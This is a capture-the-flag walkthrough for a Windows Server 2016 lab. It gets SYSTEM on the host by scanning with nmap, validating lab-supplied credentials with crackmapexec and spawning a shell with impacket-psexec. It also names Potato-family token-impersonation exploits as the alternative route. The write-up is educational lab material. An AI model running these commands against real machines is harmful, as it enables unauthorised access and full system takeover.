# Potato Protocol — CTF Walkthrough

**Category:** Windows Escalation
**Difficulty:** Medium
**Target:** POTATO (`172.31.12.172`)
**OS:** Windows Server 2016 Datacenter (Build 14393)
**Objective:** Escalate from a low-privilege service account to `NT AUTHORITY\SYSTEM` and retrieve the flag

---

## Summary

This lab is themed around Potato-family local privilege escalation exploits (RottenPotato, JuicyPotato, RoguePotato, PrintSpoofer, GodPotato), which abuse `SeImpersonatePrivilege` on Windows service accounts to coerce a SYSTEM token. In this instance, the intended entry point (lab-provided low-privilege credentials) turned out to already carry local administrator rights over SMB — allowing SYSTEM access directly via `psexec` through the Service Control Manager, which abuses the same underlying trust boundary as a manual Potato exploit.

---

## Attack Chain

### 1. Port and Service Enumeration

```bash
nmap -sC -sV -p- -T4 172.31.12.172
```

**Key findings:**

| Port | Service | Notes |
|------|---------|-------|
| 135 | msrpc | RPC endpoint mapper |
| 139/445 | SMB | Signing disabled, SMBv1 enabled |
| 3389 | RDP | TLS cert commonName = `potato` |
| 5985/5986 | WinRM | HTTP/HTTPS listener |
| 47001 | HTTPAPI | WinRM alternate |
| 49664+ | msrpc | Dynamic RPC ports |

Host is a **standalone workgroup machine** (`WORKGROUP`/`POTATO`), not domain-joined — confirmed via `rdp-ntlm-info` (`NetBIOS_Domain_Name: POTATO`) and SMB output.

### 2. Anonymous / Null Session Enumeration

```bash
smbclient -L //172.31.12.172/ -N
crackmapexec smb 172.31.12.172 -u '' -p '' --shares
enum4linux -a 172.31.12.172
```

**Result:** `STATUS_ACCESS_DENIED` across the board — null and guest sessions were disabled. This confirmed valid credentials were required, and ruled out RID cycling / anonymous share enumeration as a path forward.

### 3. Credential Validation

The lab provided a starting low-privilege credential pair: `user:user`. Validated via CrackMapExec, which flags admin-equivalent access with `(Pwn3d!)`:

```bash
crackmapexec smb 172.31.12.172 -u 'user' -p 'user'
```

```
SMB   172.31.12.172   445   POTATO   [+] potato\user:user (Pwn3d!)
```

**Finding:** The `user` account, despite its name, already held **local administrator rights** over SMB — a classic intentional lab misconfiguration.

### 4. Gaining a SYSTEM Shell

With confirmed admin access over SMB, Impacket's `psexec` module was used to obtain an interactive shell:

```bash
impacket-psexec potato/user:user@172.31.12.172
```

Under the hood, `psexec`:
1. Uploads a temporary service binary to the `ADMIN$` share
2. Registers it as a Windows service via the Service Control Manager (SCM)
3. Starts the service

Because Windows services run as `NT AUTHORITY\SYSTEM` by default, this grants an immediate SYSTEM shell:

```
C:\Windows\system32> whoami
nt authority\system
```

> **Note:** This path achieves the same practical outcome as a manual Potato-family exploit. In an environment where the low-privilege account did *not* have local admin rights, the intended path would be to check `whoami /priv` for `SeImpersonatePrivilege` and run a matching Potato binary (PrintSpoofer, GodPotato, RoguePotato, JuicyPotato) to coerce a SYSTEM token instead.

### 5. Locating the Flag

The flag was not in the most obvious locations. Full enumeration of `C:\Users` revealed additional local accounts:

```cmd
dir C:\Users
```

```
admin
Administrator
Public
techsupport
user
```

Each profile's `Desktop` and `Documents` folders were checked. Along the way, a **decoy** was found in `C:\Users\Administrator\Documents`:

```
cat            0 bytes
flag.txt.txt   0 bytes
type           0 bytes
```

These 0-byte files (including a fake `flag.txt.txt`) were a deliberate red herring. The real flag was located at:

```
C:\Users\techsupport\Documents\flag.txt   (62 bytes)
```

### 6. Reading the Flag

```cmd
type C:\Users\techsupport\Documents\flag.txt
```

```
ctf{aadjahsnsnsnsnsnsjhsnwn}
```

---

## Key Takeaways

- **Validate credentials broadly.** Tools like CrackMapExec's `(Pwn3d!)` flag can immediately reveal that a seemingly low-privilege account has admin-equivalent access — saving time versus jumping straight to a manual exploit.
- **SMB admin access = fast SYSTEM.** When full admin rights are available over SMB, `psexec`-style lateral movement is a quick way to obtain a SYSTEM shell — functionally the same trust-boundary abuse as a manual Potato exploit, just delivered through the SCM instead of token impersonation.
- **Don't trust the first flag you see.** Decoy files (0-byte `flag.txt.txt`, fake `cat`/`type` binaries) were planted to catch players who stop enumerating too early.
- **Enumerate all local profiles.** Flags aren't always under Desktop or account root — check `Documents`, `Downloads`, and `AppData` across every user directory, including accounts not visible at initial login.
- **The "long way" still matters.** If direct admin access hadn't been available, the intended path would run through `whoami /priv` → confirm `SeImpersonatePrivilege` → PrintSpoofer/GodPotato/RoguePotato/JuicyPotato depending on OS build and patch level.

---

## Tools Used

- `nmap`
- `crackmapexec`
- `smbclient`
- `enum4linux`
- `impacket-psexec`
